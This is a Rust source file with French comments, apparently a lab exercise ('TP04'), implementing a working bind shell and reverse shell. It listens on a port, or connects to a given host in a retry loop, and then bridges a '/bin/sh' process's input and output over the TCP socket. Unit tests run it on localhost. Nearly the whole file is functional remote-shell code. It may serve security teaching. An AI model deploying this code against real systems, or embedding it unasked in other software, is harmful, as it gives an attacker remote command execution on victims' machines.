//! shell_tp04 : bind/reverse shell (TP04) en Rust asynchrone.
//!
//! Deux modes :
//! - `bind`    : écoute sur un port, spawn un shell à la connexion (victime).
//! - `connect` : se reconnecte en boucle vers hôte:port puis pont le shell.
//!
//! Les événements NDJSON (`start`, `ready`, `done`, `error`) sont émis sur
//! stdout ; le flux shell transite intégralement par la socket TCP.

use anyhow::{Context, bail};
use std::net::SocketAddr;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::{TcpListener, TcpStream};
use tokio::process::Command;
use tokio::sync::mpsc;

/// Émet un événement NDJSON sur stdout (relu par le moteur).
pub fn emit(ev: &str, extra: serde_json::Value) {
    let mut v = extra;
    v["ev"] = serde_json::Value::String(ev.into());
    println!("{}", serde_json::to_string(&v).unwrap_or_default());
    let _ = std::io::Write::flush(&mut std::io::stdout());
}

/// Écoute en TCP (bind shell). `addr` ex. "0.0.0.0:4444" ou "127.0.0.1:0".
pub async fn ecouter(addr: &str) -> anyhow::Result<(TcpListener, SocketAddr)> {
    let l = TcpListener::bind(addr)
        .await
        .with_context(|| format!("bind {addr}"))?;
    let a = l.local_addr()?;
    Ok((l, a))
}

/// Connexion avec `retries` tentatives espacées de 500 ms (le listener peut
/// démarrer après le client dans une pipeline).
pub async fn connecter(hote: &str, port: u16, retries: u32) -> anyhow::Result<TcpStream> {
    let cible = format!("{hote}:{port}");
    let mut derniere = None;
    for tentative in 0..=retries {
        match TcpStream::connect(&cible).await {
            Ok(s) => {
                let _ = s.set_nodelay(true);
                return Ok(s);
            }
            Err(e) => {
                derniere = Some(e);
                if tentative < retries {
                    tokio::time::sleep(std::time::Duration::from_millis(500)).await;
                }
            }
        }
    }
    bail!(
        "connexion à {cible} impossible après {} tentatives : {derniere:?}",
        retries + 1
    )
}

/// Pont bidirectionnel socket TCP <-> processus shell.
///
/// socket -> stdin du shell ; stdout+stderr du shell -> socket (fusionnés
/// via un canal). Renvoie quand le shell meurt ou que la socket se ferme.
pub async fn pont_shell(socket: TcpStream, shell: &str) -> anyhow::Result<()> {
    let mut child = Command::new(shell)
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped())
        .kill_on_drop(true)
        .spawn()
        .with_context(|| format!("spawn de {shell}"))?;

    let mut cin = child.stdin.take().context("stdin fils")?;
    let cout = child.stdout.take().context("stdout fils")?;
    let cerr = child.stderr.take().context("stderr fils")?;
    let (mut sr, mut sw) = socket.into_split();

    // stdout/stderr du fils -> canal -> socket.
    let (tx, mut rx) = mpsc::channel::<Vec<u8>>(256);
    async fn copie<R: AsyncReadExt + Unpin + Send + 'static>(mut r: R, tx: mpsc::Sender<Vec<u8>>) {
        let mut b = [0u8; 8192];
        loop {
            match r.read(&mut b).await {
                Ok(0) | Err(_) => break,
                Ok(n) => {
                    if tx.send(b[..n].to_vec()).await.is_err() {
                        break;
                    }
                }
            }
        }
    }
    let t_out = tokio::spawn(copie(cout, tx.clone()));
    let t_err = tokio::spawn(copie(cerr, tx));
    let t_sock_out = tokio::spawn(async move {
        while let Some(d) = rx.recv().await {
            if sw.write_all(&d).await.is_err() {
                break;
            }
        }
    });

    // socket -> stdin du fils
    let t_in = tokio::spawn(async move {
        let mut b = [0u8; 8192];
        loop {
            match sr.read(&mut b).await {
                Ok(0) | Err(_) => break,
                Ok(n) => {
                    if cin.write_all(&b[..n]).await.is_err() {
                        break;
                    }
                }
            }
        }
    });

    let _ = child.wait().await;
    t_out.abort();
    t_err.abort();
    t_sock_out.abort();
    t_in.abort();
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    /// Victime bind : un client TCP envoie une commande, relit sa sortie.
    #[tokio::test]
    async fn bind_shell_echo() {
        let (listener, addr) = ecouter("127.0.0.1:0").await.unwrap();
        tokio::spawn(async move {
            let (sock, _) = listener.accept().await.unwrap();
            pont_shell(sock, "/bin/sh").await.unwrap();
        });
        let mut c = connecter(&addr.ip().to_string(), addr.port(), 5)
            .await
            .unwrap();
        c.write_all(b"echo test-tp04-$((1+1))\n").await.unwrap();
        let mut buf = vec![0u8; 256];
        let n = tokio::time::timeout(std::time::Duration::from_secs(5), c.read(&mut buf))
            .await
            .expect("timeout lecture")
            .unwrap();
        let s = String::from_utf8_lossy(&buf[..n]);
        assert!(s.contains("test-tp04-2"), "sortie inattendue : {s}");
    }

    /// connecter() réessaie quand le listener arrive en retard.
    #[tokio::test]
    async fn connect_retry() {
        // Alloue un port, libère-le, puis le client tente avant le listener.
        let provisoire = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let port = provisoire.local_addr().unwrap().port();
        drop(provisoire);
        let t = tokio::spawn(connecter("127.0.0.1", port, 10));
        tokio::time::sleep(std::time::Duration::from_millis(300)).await;
        let l = TcpListener::bind(("127.0.0.1", port)).await.unwrap();
        let (sock, _) = l.accept().await.unwrap();
        drop(sock);
        assert!(t.await.unwrap().is_ok());
    }
}
